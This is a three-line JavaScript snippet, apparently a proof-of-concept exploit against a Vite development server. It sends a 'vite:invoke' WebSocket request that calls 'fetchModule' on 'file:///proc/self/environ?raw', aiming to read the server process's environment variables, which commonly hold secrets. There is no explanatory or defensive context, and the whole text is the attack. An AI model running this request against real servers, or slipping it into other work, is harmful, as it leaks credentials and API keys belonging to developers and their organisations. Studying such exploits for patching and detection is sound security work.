const headers = {"Sec-WebSocket-Key": "test"};
const request = {event: "vite:invoke", data: {name: "fetchModule", data: ["file:///proc/self/environ?raw"]}};
socket.write(JSON.stringify(request));
